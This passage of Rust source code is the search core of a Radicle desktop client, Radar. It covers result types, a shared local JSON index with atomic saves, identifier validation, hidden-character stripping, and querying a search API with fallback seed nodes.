// Search core for Radar.
//
// The API types, the local index format, `format_timestamp` and `app_url` are
// ported from rad-meta (https://github.com/killerdevildog/rad-meta),
// Copyright (c) 2026 Quaylyn Rimer (KillerDevildog), MIT License.
// See NOTICE for the full attribution.

use crate::i18n::{t, tn};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};

const DEFAULT_BASE_URL: &str = "https://search.radicle.xyz";
/// Same file rad-meta uses, so the CLI and the app share saved results.
const INDEX_FILE: &str = ".rad-meta-index.json";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Repo,
    Issue,
    Patch,
}

impl Kind {
    pub const ALL: [Kind; 3] = [Kind::Repo, Kind::Issue, Kind::Patch];

    /// The value the search API expects after `type:`.
    pub fn query_name(self) -> &'static str {
        match self {
            Kind::Repo => "repo",
            Kind::Issue => "issue",
            Kind::Patch => "patch",
        }
    }

    /// The plural name, as tabs and the sidebar show it.
    pub fn label(self) -> String {
        match self {
            Kind::Repo => t!("kind.repos"),
            Kind::Issue => t!("kind.issues"),
            Kind::Patch => t!("kind.patches"),
        }
    }
}

/// A whole search answer, read strictly. The app reads answers with
/// `parse_results`, which skips what it can't read; tests use this.
#[cfg(test)]
#[derive(Debug, Serialize, Deserialize)]
pub struct ApiResponse {
    pub results: Vec<SearchResult>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
#[serde(tag = "type", rename_all = "lowercase")]
pub enum SearchResult {
    Repo(RepoResult),
    Issue(IssueResult),
    Patch(PatchResult),
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct RepoResult {
    pub rid: String,
    pub name: Option<String>,
    pub description: Option<String>,
    pub delegates: Option<Vec<String>>,
    pub head: Option<String>,
    pub seeding: Option<u32>,
    pub patches: Option<u32>,
    pub issues: Option<u32>,
    pub timestamp: Option<i64>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct IssueResult {
    pub rid: String,
    pub id: Option<String>,
    pub title: Option<String>,
    pub description: Option<String>,
    pub timestamp: Option<i64>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PatchResult {
    pub rid: String,
    pub id: Option<String>,
    pub title: Option<String>,
    pub description: Option<String>,
    pub timestamp: Option<i64>,
}

impl SearchResult {
    pub fn kind(&self) -> Kind {
        match self {
            SearchResult::Repo(_) => Kind::Repo,
            SearchResult::Issue(_) => Kind::Issue,
            SearchResult::Patch(_) => Kind::Patch,
        }
    }

    pub fn rid(&self) -> &str {
        match self {
            SearchResult::Repo(r) => &r.rid,
            SearchResult::Issue(i) => &i.rid,
            SearchResult::Patch(p) => &p.rid,
        }
    }

    /// Issue or patch id; repos have none.
    pub fn id(&self) -> Option<&str> {
        match self {
            SearchResult::Repo(_) => None,
            SearchResult::Issue(i) => i.id.as_deref(),
            SearchResult::Patch(p) => p.id.as_deref(),
        }
    }

    pub fn title(&self) -> &str {
        match self {
            SearchResult::Repo(r) => r
                .name
                .as_deref()
                .unwrap_or_else(|| crate::i18n::text_static("result.unnamed")),
            SearchResult::Issue(i) => i
                .title
                .as_deref()
                .unwrap_or_else(|| crate::i18n::text_static("result.untitled")),
            SearchResult::Patch(p) => p
                .title
                .as_deref()
                .unwrap_or_else(|| crate::i18n::text_static("result.untitled")),
        }
    }

    pub fn description(&self) -> &str {
        match self {
            SearchResult::Repo(r) => r.description.as_deref(),
            SearchResult::Issue(i) => i.description.as_deref(),
            SearchResult::Patch(p) => p.description.as_deref(),
        }
        .unwrap_or("")
    }

    pub fn timestamp(&self) -> Option<i64> {
        match self {
            SearchResult::Repo(r) => r.timestamp,
            SearchResult::Issue(i) => i.timestamp,
            SearchResult::Patch(p) => p.timestamp,
        }
    }

    pub fn updated(&self) -> String {
        self.timestamp().map(format_timestamp).unwrap_or_default()
    }

    /// The result's page in the Radicle web app, served from `node`.
    pub fn url_on(&self, node: &str) -> String {
        app_url(node, self.rid(), self.kind(), self.id())
    }

    /// Key in the local index. Repos keep rad-meta's plain RID key. Issues and
    /// patches add their id, so they don't overwrite the repo they belong to.
    /// One without an id (dropped by the parsers, but a saved file may hold
    /// one) gets its kind instead, so it never shares the repository's key.
    pub fn index_key(&self) -> String {
        match (self.kind(), self.id()) {
            (Kind::Repo, _) => self.rid().to_string(),
            (_, Some(id)) => format!("{}/{}", self.rid(), id),
            (kind, None) => format!("{}/{}", self.rid(), kind.query_name()),
        }
    }

    /// True when the identifiers that reach URLs, seed requests and the
    /// copied clone command have a safe shape: the RID is `rad:` plus base58,
    /// an issue or patch has a hex id, and a repository head is hex.
    pub fn is_valid(&self) -> bool {
        if !is_rid(self.rid()) {
            return false;
        }
        match self {
            SearchResult::Repo(repo) => repo.head.as_deref().is_none_or(is_hex),
            SearchResult::Issue(_) | SearchResult::Patch(_) => self.id().is_some_and(is_hex),
        }
    }

    /// The same result with hidden characters taken out of its name, title
    /// and description. Ids, RIDs and heads are left as they are.
    pub fn shown(self) -> Self {
        let line = |text: Option<String>| text.map(|text| shown_line(&text));
        let block = |text: Option<String>| text.map(|text| shown_text(&text));
        match self {
            SearchResult::Repo(mut repo) => {
                repo.name = line(repo.name);
                repo.description = block(repo.description);
                SearchResult::Repo(repo)
            }
            SearchResult::Issue(mut issue) => {
                issue.title = line(issue.title);
                issue.description = block(issue.description);
                SearchResult::Issue(issue)
            }
            SearchResult::Patch(mut patch) => {
                patch.title = line(patch.title);
                patch.description = block(patch.description);
                SearchResult::Patch(patch)
            }
        }
    }

    /// Case-insensitive match against title, description and RID.
    pub fn matches_text(&self, query: &str) -> bool {
        let query = query.trim().to_lowercase();
        if query.is_empty() {
            return true;
        }
        self.rid().to_lowercase().contains(&query)
            || self.title().to_lowercase().contains(&query)
            || self.description().to_lowercase().contains(&query)
    }
}

const BASE58: &str = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";

/// A Radicle repository id: `rad:` followed by base58 characters only.
pub fn is_rid(text: &str) -> bool {
    text.strip_prefix("rad:").is_some_and(|rest| {
        !rest.is_empty() && rest.len() <= 64 && rest.chars().all(|c| BASE58.contains(c))
    })
}

/// An issue, patch or commit id: hex digits only.
pub fn is_hex(text: &str) -> bool {
    !text.is_empty() && text.len() <= 64 && text.chars().all(|c| c.is_ascii_hexdigit())
}

/// Keeps only results whose identifiers are safe to use, with their text
/// ready to show.
fn valid(results: Vec<SearchResult>) -> Vec<SearchResult> {
    results
        .into_iter()
        .filter(SearchResult::is_valid)
        .map(SearchResult::shown)
        .collect()
}

// --- Hidden characters ---

/// Characters that change how text around them is shown without being seen
/// themselves: the bidirectional embeddings, overrides and isolates (which
/// can make `exe.txt` read as `txt.exe`), the direction marks, and control
/// characters. Newline and tab are kept where text runs over several lines.
fn is_hidden(c: char, multiline: bool) -> bool {
    matches!(
        c,
        '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}' | '\u{061C}'
    ) || (c.is_control() && !(multiline && (c == '\n' || c == '\t')))
}

/// Text written by others, such as a description or a README, without the
/// hidden characters. Line breaks and tabs stay.
pub fn shown_text(text: &str) -> String {
    text.chars().filter(|&c| !is_hidden(c, true)).collect()
}

/// One line written by others, such as a name or a title, without the hidden
/// characters. A line break or tab becomes a space.
pub fn shown_line(text: &str) -> String {
    text.chars()
        .filter_map(|c| match c {
            '\n' | '\t' => Some(' '),
            c if is_hidden(c, false) => None,
            c => Some(c),
        })
        .collect()
}

// --- Local index (file format shared with rad-meta) ---

/// The saved index. The file is shared with rad-meta, so Radar keeps
/// whatever it doesn't understand: entries of an unknown type or shape,
/// unknown fields of the entries it reads, and every top-level key besides
/// `entries` (rad-meta's `nodes` and anything newer). Only entries Radar
/// changes are written in Radar's own shape.
#[derive(Debug, Default, Clone)]
pub struct LocalIndex {
    /// The entries Radar can read, by key. Read-only outside this module:
    /// change entries with `set`, so the file copy stays in step.
    pub entries: HashMap<String, SearchResult>,
    /// Every entry as it is in the file, read or not, written back as it is.
    stored: serde_json::Map<String, serde_json::Value>,
    /// Top-level keys other than `entries`, kept untouched.
    other: serde_json::Map<String, serde_json::Value>,
}

/// The file's shape, without reading the entries themselves.
#[derive(Serialize, Deserialize)]
struct IndexFile {
    #[serde(default)]
    entries: serde_json::Map<String, serde_json::Value>,
    #[serde(flatten)]
    other: serde_json::Map<String, serde_json::Value>,
}

impl From<IndexFile> for LocalIndex {
    fn from(file: IndexFile) -> Self {
        let entries = file
            .entries
            .iter()
            .filter_map(|(key, value)| {
                // The file keeps what it holds; only what is shown is cleaned.
                SearchResult::deserialize(value)
                    .ok()
                    .map(|result| (key.clone(), result.shown()))
            })
            .collect();
        LocalIndex {
            entries,
            stored: file.entries,
            other: file.other,
        }
    }
}

impl<'de> Deserialize<'de> for LocalIndex {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        IndexFile::deserialize(deserializer).map(Self::from)
    }
}

impl Serialize for LocalIndex {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        use serde::ser::SerializeMap;
        // The file's shape: `entries` first, then the other keys.
        let mut map = serializer.serialize_map(Some(1 + self.other.len()))?;
        map.serialize_entry("entries", &self.stored)?;
        for (key, value) in &self.other {
            if key != "entries" {
                map.serialize_entry(key, value)?;
            }
        }
        map.end()
    }
}

/// What reading the index file found.
enum ReadIndex {
    /// The index, and the file's bytes as read (`None` when there is no file).
    Read(LocalIndex, Option<Vec<u8>>),
    /// The file as a whole could not be read; a copy is kept at this path.
    Damaged(PathBuf),
}

/// How many times a save starts over when another program changes the file
/// while Radar is writing it.
const SAVE_ATTEMPTS: usize = 5;

impl LocalIndex {
    pub fn path() -> PathBuf {
        dirs::home_dir()
            .unwrap_or_else(|| PathBuf::from("."))
            .join(INDEX_FILE)
    }

    #[cfg(test)]
    pub fn load_from(path: &std::path::Path) -> Result<Self> {
        if !path.exists() {
            return Ok(Self::default());
        }
        let contents = fs::read_to_string(path)
            .with_context(|| format!("Failed to read index file: {}", path.display()))?;
        serde_json::from_str(&contents)
            .with_context(|| format!("Failed to parse index file: {}", path.display()))
    }

    /// Loads the index for the window. A file that can't be parsed is never
    /// lost: it is copied next to itself as `.bad` and the index starts
    /// empty. The second value is a message for the user when something
    /// went wrong.
    pub fn open(path: &Path) -> (Self, Option<String>) {
        match Self::read_or_recover(path) {
            Ok(ReadIndex::Read(index, _)) => (index, None),
            Ok(ReadIndex::Damaged(backup)) => (
                Self::default(),
                Some(t!("index.damaged", backup = backup.display())),
            ),
            Err(error) => (Self::default(), Some(format!("{error:#}"))),
        }
    }

    /// Reads the file as it is now. A file that doesn't parse as a whole is
    /// backed up to `.bad`. Fails only when the file can't be read at all.
    fn read_or_recover(path: &Path) -> Result<ReadIndex> {
        let contents = match fs::read(path) {
            Ok(contents) => contents,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                return Ok(ReadIndex::Read(Self::default(), None));
            }
            Err(error) => {
                return Err(anyhow::Error::new(error)
                    .context(t!("index.read_failed", path = path.display())));
            }
        };
        // An empty file holds nothing to lose: read it as an empty index.
        if contents.iter().all(u8::is_ascii_whitespace) {
            return Ok(ReadIndex::Read(Self::default(), Some(contents)));
        }
        match serde_json::from_slice(&contents) {
            Ok(index) => Ok(ReadIndex::Read(index, Some(contents))),
            Err(_) => Ok(ReadIndex::Damaged(back_up_damaged(path, &contents)?)),
        }
    }

    /// Makes one result saved or not saved in the file, as the user asked:
    /// reads the file again first, so what another program wrote since is
    /// kept, applies only this change and writes atomically. A file that
    /// can't be read as a whole is never written over: it is backed up and
    /// the save fails with a message saying so. Returns the index as written.
    pub fn set_in_file(path: &Path, result: &SearchResult, saved: bool) -> Result<Self> {
        Self::set_in_file_with(path, result, saved, &mut || {})
    }

    /// Brings a saved repository's name, description and date up to date in
    /// the file, the same careful way as `set_in_file`. Only those fields of
    /// its entry change; nothing is written when none did or when it is not
    /// saved. Returns the index as it is now.
    pub fn refresh_in_file(path: &Path, rid: &str, fresh: &Fresh) -> Result<Self> {
        Self::change_in_file(path, &mut |index| index.refresh(rid, fresh), &mut || {})
    }

    /// `set_in_file`, calling `before_write` between reading the file and
    /// writing it, so tests can play another program writing meanwhile.
    fn set_in_file_with(
        path: &Path,
        result: &SearchResult,
        saved: bool,
        before_write: &mut dyn FnMut(),
    ) -> Result<Self> {
        Self::change_in_file(path, &mut |index| index.set(result, saved), before_write)
    }

    /// Reads the file, applies `change` and writes it if anything changed,
    /// starting over when another program wrote it meanwhile.
    fn change_in_file(
        path: &Path,
        change: &mut dyn FnMut(&mut Self) -> bool,
        before_write: &mut dyn FnMut(),
    ) -> Result<Self> {
        for _ in 0..SAVE_ATTEMPTS {
            let (mut index, read) = match Self::read_or_recover(path)? {
                ReadIndex::Read(index, read) => (index, read),
                ReadIndex::Damaged(backup) => anyhow::bail!(t!(
                    "index.not_overwritten",
                    path = path.display(),
                    backup = backup.display()
                )),
            };
            if !change(&mut index) {
                return Ok(index);
            }
            before_write();
            // Another program wrote the file since it was read: start over
            // from its version, so nothing it wrote is lost.
            if fs::read(path).ok() != read {
                continue;
            }
            index.save_to(path)?;
            return Ok(index);
        }
        anyhow::bail!(t!("index.busy"))
    }

    /// Writes to a temporary file with a unique name beside the index,
    /// flushes it to disk, then renames it over the index, so a crash never
    /// leaves a half-written file.
    pub fn save_to(&self, path: &Path) -> Result<()> {
        use std::io::Write;
        let contents = serde_json::to_string_pretty(self)?;
        let temp = temp_path(path);
        let mut created = false;
        let written = (|| -> std::io::Result<()> {
            let mut file = fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .open(&temp)?;
            created = true;
            file.write_all(contents.as_bytes())?;
            file.sync_all()?;
            drop(file);
            fs::rename(&temp, path)
        })()
        .with_context(|| format!("Failed to write index file: {}", path.display()));
        if written.is_err() && created {
            fs::remove_file(&temp).ok();
        }
        written
    }

    /// Whether the file holds an entry under this result's key, readable
    /// or not.
    pub fn contains(&self, result: &SearchResult) -> bool {
        self.stored.contains_key(&result.index_key())
    }

    /// Makes the result saved or not. An entry already in the file under
    /// the same key is left as it is. Returns true when anything changed.
    pub fn set(&mut self, result: &SearchResult, saved: bool) -> bool {
        let key = result.index_key();
        if saved {
            if self.stored.contains_key(&key) {
                return false;
            }
            let Ok(value) = serde_json::to_value(result) else {
                return false;
            };
            self.stored.insert(key.clone(), value);
            self.entries.insert(key, result.clone());
            true
        } else {
            self.entries.remove(&key);
            self.stored.remove(&key).is_some()
        }
    }

    /// The fields of a saved repository's entry that `fresh` would change,
    /// with their new values. Empty when it is not a saved repository.
    fn stale_fields(&self, rid: &str, fresh: &Fresh) -> Vec<(&'static str, serde_json::Value)> {
        let Some(serde_json::Value::Object(entry)) = self.stored.get(rid) else {
            return Vec::new();
        };
        if entry.get("type").and_then(serde_json::Value::as_str) != Some("repo") {
            return Vec::new();
        }
        [
            ("name", fresh.name.clone().map(serde_json::Value::from)),
            (
                "description",
                fresh.description.clone().map(serde_json::Value::from),
            ),
            ("timestamp", fresh.updated.map(serde_json::Value::from)),
        ]
        .into_iter()
        .filter_map(|(field, value)| Some((field, value?)))
        .filter(|(field, value)| entry.get(*field) != Some(value))
        .collect()
    }

    /// True when `refresh` would change anything.
    pub fn is_stale(&self, rid: &str, fresh: &Fresh) -> bool {
        !self.stale_fields(rid, fresh).is_empty()
    }

    /// Writes what a seed node now says about a saved repository into its
    /// entry: the name, description and date it gave. Other fields, and
    /// fields Radar doesn't know, stay as they are. Returns true when
    /// anything changed.
    pub fn refresh(&mut self, rid: &str, fresh: &Fresh) -> bool {
        let changes = self.stale_fields(rid, fresh);
        let Some(serde_json::Value::Object(entry)) = self.stored.get_mut(rid) else {
            return false;
        };
        if changes.is_empty() {
            return false;
        }
        for (field, value) in changes {
            entry.insert(field.to_string(), value);
        }
        let value = serde_json::Value::Object(entry.clone());
        match SearchResult::deserialize(&value) {
            Ok(result) => {
                self.entries.insert(rid.to_string(), result.shown());
            }
            Err(_) => {
                self.entries.remove(rid);
            }
        }
        true
    }

    /// Saved entries, newest first. Entries with unsafe identifiers, and
    /// entries Radar can't read, stay in the file but are not listed.
    pub fn sorted(&self) -> Vec<SearchResult> {
        let mut entries: Vec<SearchResult> = self
            .entries
            .values()
            .filter(|result| result.is_valid())
            .cloned()
            .collect();
        entries.sort_by(|a, b| {
            b.timestamp()
                .cmp(&a.timestamp())
                .then_with(|| a.title().cmp(b.title()))
        });
        entries
    }
}

/// What a seed node says about a repository now, for its saved entry.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Fresh {
    pub name: Option<String>,
    pub description: Option<String>,
    pub updated: Option<i64>,
}

impl Fresh {
    pub fn of(detail: &RepoDetail) -> Self {
        Fresh {
            name: detail.name.clone(),
            description: detail.description.clone(),
            updated: detail.updated,
        }
    }

    /// True when the node said something to write.
    pub fn is_empty(&self) -> bool {
        self.name.is_none() && self.description.is_none() && self.updated.is_none()
    }
}

/// `path` with `suffix` added to its file name.
fn sibling(path: &Path, suffix: &str) -> PathBuf {
    let mut name = path.file_name().unwrap_or_default().to_os_string();
    name.push(suffix);
    path.with_file_name(name)
}

/// A temporary name beside `path` that no other save uses: the process id
/// keeps two windows apart, the counter two saves in one window.
fn temp_path(path: &Path) -> PathBuf {
    static COUNTER: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    sibling(path, &format!(".{}.{n}.tmp", std::process::id()))
}

/// Copies a damaged index to `<name>.bad` (or `.bad.1`, `.bad.2`, ... when
/// that is taken by a different file). An identical copy is reused.
fn back_up_damaged(path: &Path, contents: &[u8]) -> Result<PathBuf> {
    for n in 0..1000 {
        let backup = sibling(
            path,
            &if n == 0 {
                ".bad".to_string()
            } else {
                format!(".bad.{n}")
            },
        );
        match fs::read(&backup) {
            Ok(existing) if existing == contents => return Ok(backup),
            Ok(_) => continue,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                fs::write(&backup, contents)
                    .with_context(|| t!("index.backup_failed_at", backup = backup.display()))?;
                return Ok(backup);
            }
            Err(_) => continue,
        }
    }
    anyhow::bail!(t!("index.backup_failed", path = path.display()))
}

// --- HTTP ---

// Connections, proxies and certificates are in `net`.

fn base_url() -> String {
    std::env::var("RADICLE_SEARCH_BASE_URL").unwrap_or_else(|_| DEFAULT_BASE_URL.to_string())
}

/// Host name of the search service in use, as the sidebar names it.
pub fn search_host() -> String {
    host_of(&base_url())
}

/// Why a search failed. Only `Down` means the service is out.
#[derive(Debug)]
pub enum SearchError {
    /// Unreachable, timed out, cut off, or a server error (5xx).
    Down(anyhow::Error),
    /// The service answered, but refused this query (4xx) or sent an answer
    /// that could not be read.
    Failed(anyhow::Error),
}

impl std::fmt::Display for SearchError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            SearchError::Down(error) | SearchError::Failed(error) => write!(f, "{error:#}"),
        }
    }
}

/// The failure in words that name the host and the kind of failure, never
/// the address: that holds the search text, and this ends up in the log.
fn search_error(host: &str, error: ureq::Error) -> SearchError {
    match error {
        ureq::Error::Status(code, _) if code >= 500 => {
            SearchError::Down(anyhow::anyhow!("The search API returned status {code}"))
        }
        ureq::Error::Status(code, _) => {
            SearchError::Failed(anyhow::anyhow!("The search API returned status {code}"))
        }
        error => SearchError::Down(anyhow::anyhow!(
            "Could not reach {host}: {}",
            crate::net::reason(&error)
        )),
    }
}

#[derive(Deserialize)]
struct RawResponse {
    results: Vec<serde_json::Value>,
}

/// Reads a search answer one result at a time: a result of a type Radar
/// doesn't know, or one it can't read, is skipped instead of failing the rest.
fn parse_results(json: &str) -> Result<Vec<SearchResult>> {
    let raw: RawResponse =
        serde_json::from_str(json).context("Could not read the search API response")?;
    Ok(valid(
        raw.results
            .into_iter()
            .filter_map(|value| serde_json::from_value(value).ok())
            .collect(),
    ))
}

/// Runs one query against the search API. Blocking: call it off the UI thread.
pub fn query(query: &str) -> Result<Vec<SearchResult>, SearchError> {
    query_at(&base_url(), query)
}

/// Runs one query against the search API at `base`. Blocking.
pub(crate) fn query_at(base: &str, query: &str) -> Result<Vec<SearchResult>, SearchError> {
    let url = format!("{base}/api/query?q={}", urlencoding::encode(query));
    let body = crate::net::get(&url)
        .call()
        .map_err(|error| search_error(crate::net::host(base), error))?
        .into_string()
        .map_err(|error| {
            SearchError::Down(
                anyhow::Error::new(error).context("The search API answer was cut off"),
            )
        })?;
    parse_results(&body).map_err(SearchError::Failed)
}

// --- Cancelling ---

/// Tells blocking work that its answer is no longer wanted. A request already
/// on the wire runs to its end; the work stops before the next one.
#[derive(Clone, Debug, Default)]
pub struct Cancel(Arc<AtomicBool>);

impl Cancel {
    pub fn cancel(&self) {
        self.0.store(true, Ordering::SeqCst);
    }

    pub fn is_cancelled(&self) -> bool {
        self.0.load(Ordering::SeqCst)
    }

    fn check(&self) -> Result<()> {
        if self.is_cancelled() {
            return Err(anyhow::Error::new(Cancelled));
        }
        Ok(())
    }
}

/// The error returned by work that was told to stop.
#[derive(Debug)]
pub struct Cancelled;

impl std::fmt::Display for Cancelled {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("Stopped: the answer is no longer needed")
    }
}

impl std::error::Error for Cancelled {}

/// True when `error` comes from work that was told to stop.
pub fn was_cancelled(error: &anyhow::Error) -> bool {
    error.is::<Cancelled>()
}

// --- Seed node ---
//
// A seed node's HTTP API (radicle-httpd) does two jobs here. It is the
// fallback when search.radicle.xyz is down: it can search repositories by
// term, though not issues or patches, and its answers carry no dates. It is
// also where the reading pane gets what the search index leaves out: delegate
// names and the README.

/// Seed nodes tried in order when nothing else is set. Checked on
/// 2026-12-12: all four answer `/repos/search`, `/repos/:rid` and
/// `/commits`. oak comes first because radicle.network's own search asks it
/// and it knows far more of the network (heartwood: 484 seeds there, 7 on
/// iris). The others are under their current names; the old ones
/// (iris.radicle.xyz, rosa.radicle.xyz, seed.radicle.xyz) are the same nodes.
const DEFAULT_SEEDS: [&str; 4] = [
    "https://oak.radicle.garden",
    "https://iris.radicle.network",
    "https://rosa.radicle.network",
    "https://seed.radicle.dev",
];
/// The node caps a page at 100 repos whatever is asked for.
pub const SEED_PAGE_SIZE: usize = 100;

/// The file that can replace the default list: one address per line, `#`
/// starts a comment. In the system's config folder, next to `window.json`.
pub fn seeds_file() -> Option<std::path::PathBuf> {
    dirs::config_dir().map(|dir| dir.join("radar").join("seeds.txt"))
}

/// Reads a list of seed addresses: separated by lines, commas or spaces, with
/// `#` comments. Anything that isn't an http(s) address is skipped.
pub fn parse_seed_list_text(text: &str) -> Vec<String> {
    let mut seeds: Vec<String> = Vec::new();
    for line in text.lines() {
        let line = line.split('#').next().unwrap_or("");
        for item in line.split([',', ' ', '\t']) {
            let item = item.trim().trim_end_matches('/');
            let lower = item.to_ascii_lowercase();
            let host = lower
                .strip_prefix("https://")
                .or_else(|| lower.strip_prefix("http://"));
            if host.is_some_and(|host| !host.is_empty()) && !seeds.iter().any(|s| s == item) {
                seeds.push(item.to_string());
            }
        }
    }
    seeds
}

/// The seed nodes to try, in order: `RADICLE_SEED_BASE_URL` if set (one or
/// more addresses), else `seeds.txt` if it lists any, else the defaults.
pub fn seed_urls() -> Vec<String> {
    let from_env = std::env::var("RADICLE_SEED_BASE_URL")
        .map(|value| parse_seed_list_text(&value))
        .unwrap_or_default();
    if !from_env.is_empty() {
        return from_env;
    }
    let from_file = seeds_file()
        .and_then(|path| std::fs::read_to_string(path).ok())
        .map(|text| parse_seed_list_text(&text))
        .unwrap_or_default();
    if !from_file.is_empty() {
        return from_file;
    }
    DEFAULT_SEEDS.iter().map(|seed| seed.to_string()).collect()
}

/// Host name of a seed address, for messages: no scheme, path or query.
pub fn host_of(url: &str) -> String {
    url.split("://")
        .last()
        .unwrap_or(url)
        .split(['/', '?', '#'])
        .next()
        .unwrap_or_default()
        .to_string()
}

/// How long a node that failed (unreachable, a server error, a rate limit)
/// is asked only after the others.
pub const SEED_REST: std::time::Duration = std::time::Duration::from_secs(5 * 60);

/// Which seed nodes failed lately, and when. A node that answers, or that
/// only lacks one repository, is not in here.
#[derive(Default)]
struct SeedHealth {
    failed: std::collections::HashMap<String, std::time::Instant>,
}

impl SeedHealth {
    /// The nodes in the order to try them: the configured order, with nodes
    /// that failed in the last `SEED_REST` moved to the end. They are still
    /// asked when every other node fails.
    fn order(&self, nodes: Vec<String>, now: std::time::Instant) -> Vec<String> {
        let resting = |node: &String| {
            self.failed
                .get(node)
                .is_some_and(|at| now.saturating_duration_since(*at) < SEED_REST)
        };
        let (resting, ready): (Vec<String>, Vec<String>) = nodes.into_iter().partition(resting);
        ready.into_iter().chain(resting).collect()
    }

    /// Records what one request to `node` came to.
    fn record(&mut self, node: &str, fetch: &Fetch, now: std::time::Instant) {
        match fetch {
            Fetch::Unavailable(_) => {
                self.failed.insert(node.to_string(), now);
            }
            // It answered, even if only to say it lacks this repository.
            Fetch::Body(_) | Fetch::NotFound | Fetch::Refused(_) => {
                self.failed.remove(node);
            }
        }
    }
}

static SEED_HEALTH: std::sync::LazyLock<std::sync::Mutex<SeedHealth>> =
    std::sync::LazyLock::new(Default::default);

/// Host name of the seed node to be asked first: the first configured one
/// that has not failed lately.
pub fn seed_host() -> String {
    let nodes = seed_urls();
    let ordered = match SEED_HEALTH.lock() {
        Ok(health) => health.order(nodes, std::time::Instant::now()),
        Err(_) => nodes,
    };
    host_of(ordered.first().map_or("", String::as_str))
}

/// What one request to one seed node came to.
#[derive(Debug)]
enum Fetch {
    Body(String),
    NotFound,
    /// Unreachable, cut off, a server error or a rate limit: another node
    /// may still answer.
    Unavailable(anyhow::Error),
    /// The node refused the request (4xx): another node would too.
    Refused(anyhow::Error),
}

/// Fetches `path` from the seed node at `base`. Blocking.
type Fetcher<'a> = &'a dyn Fn(&str, &str) -> Fetch;

fn fetch_seed(base: &str, path: &str) -> Fetch {
    let host = host_of(base);
    // The path can hold search words: errors name the host only.
    match crate::net::get(&format!("{base}/api/v1/{path}")).call() {
        Ok(response) => match response.into_string() {
            Ok(body) => Fetch::Body(body),
            Err(error) => Fetch::Unavailable(
                anyhow::Error::new(error).context(format!("The answer from {host} was cut off")),
            ),
        },
        Err(ureq::Error::Status(404, _)) => Fetch::NotFound,
        Err(ureq::Error::Status(code, _)) if code >= 500 || code == 429 => Fetch::Unavailable(
            anyhow::anyhow!("The seed node {host} returned status {code}"),
        ),
        Err(ureq::Error::Status(code, _)) => Fetch::Refused(anyhow::anyhow!(
            "The seed node {host} returned status {code}"
        )),
        Err(error) => Fetch::Unavailable(anyhow::anyhow!(
            "Could not reach the seed node {host}: {}",
            crate::net::reason(&error)
        )),
    }
}

/// What trying one node came to.
enum Attempt<T> {
    Done(T),
    /// Try the next node, keeping this reason in case none answers.
    Next(anyhow::Error),
    /// Stop: the request itself is the problem.
    Stop(anyhow::Error),
}

/// Tries each node in turn until one gives an answer. Returns the answer and
/// the address of the node that gave it.
fn first_answer<T>(
    nodes: &[String],
    cancel: &Cancel,
    mut attempt: impl FnMut(&str) -> Attempt<T>,
) -> Result<(T, String)> {
    let mut reasons = Vec::new();
    for node in nodes {
        cancel.check()?;
        match attempt(node) {
            Attempt::Done(value) => return Ok((value, node.clone())),
            Attempt::Next(error) => reasons.push(format!("{error:#}")),
            Attempt::Stop(error) => return Err(error),
        }
    }
    match reasons.len() {
        0 => anyhow::bail!("No seed node is set"),
        1 => anyhow::bail!("{}", reasons.remove(0)),
        _ => anyhow::bail!("No seed node answered: {}", reasons.join("; ")),
    }
}

/// Runs `job` over the configured nodes, in their order but with the ones
/// that failed lately last, and notes which nodes fail this time.
fn with_seeds<T>(job: impl FnOnce(&[String], Fetcher) -> Result<(T, String)>) -> Result<T> {
    with_seeds_at(
        &SEED_HEALTH,
        seed_urls(),
        &fetch_seed,
        &std::time::Instant::now,
        job,
    )
}

/// `with_seeds` with the health record, the nodes, the fetcher and the clock
/// passed in, so tests need neither the network nor real time.
fn with_seeds_at<T>(
    health: &std::sync::Mutex<SeedHealth>,
    nodes: Vec<String>,
    fetch: Fetcher,
    now: &dyn Fn() -> std::time::Instant,
    job: impl FnOnce(&[String], Fetcher) -> Result<(T, String)>,
) -> Result<T> {
    let nodes = match health.lock() {
        Ok(health) => health.order(nodes, now()),
        Err(_) => nodes,
    };
    let noting = |node: &str, path: &str| {
        let answer = fetch(node, path);
        if let Ok(mut health) = health.lock() {
            health.record(node, &answer, now());
        }
        answer
    };
    job(&nodes, &noting).map(|(value, _)| value)
}

#[derive(Deserialize)]
struct SeedDelegate {
    id: String,
    alias: Option<String>,
}

#[derive(Deserialize)]
struct SeedOpenCount {
    #[serde(default)]
    open: u32,
}

/// A repository as `/repos` and `/repos/:rid` return it.
#[derive(Deserialize)]
struct SeedRepo {
    rid: String,
    #[serde(default)]
    seeding: u32,
    #[serde(default)]
    delegates: Vec<SeedDelegate>,
    #[serde(default)]
    payloads: SeedPayloads,
}

#[derive(Deserialize, Default)]
struct SeedPayloads {
    #[serde(rename = "xyz.radicle.project")]
    project: Option<SeedProject>,
}

#[derive(Deserialize)]
struct SeedProject {
    data: SeedProjectData,
    #[serde(default)]
    meta: SeedProjectMeta,
}

#[derive(Deserialize)]
struct SeedProjectData {
    name: Option<String>,
    description: Option<String>,
}

#[derive(Deserialize, Default)]
struct SeedProjectMeta {
    head: Option<String>,
    issues: Option<SeedOpenCount>,
    patches: Option<SeedOpenCount>,
    /// When the head commit was made. Newer nodes send it, in milliseconds.
    #[serde(default, rename = "lastCommit")]
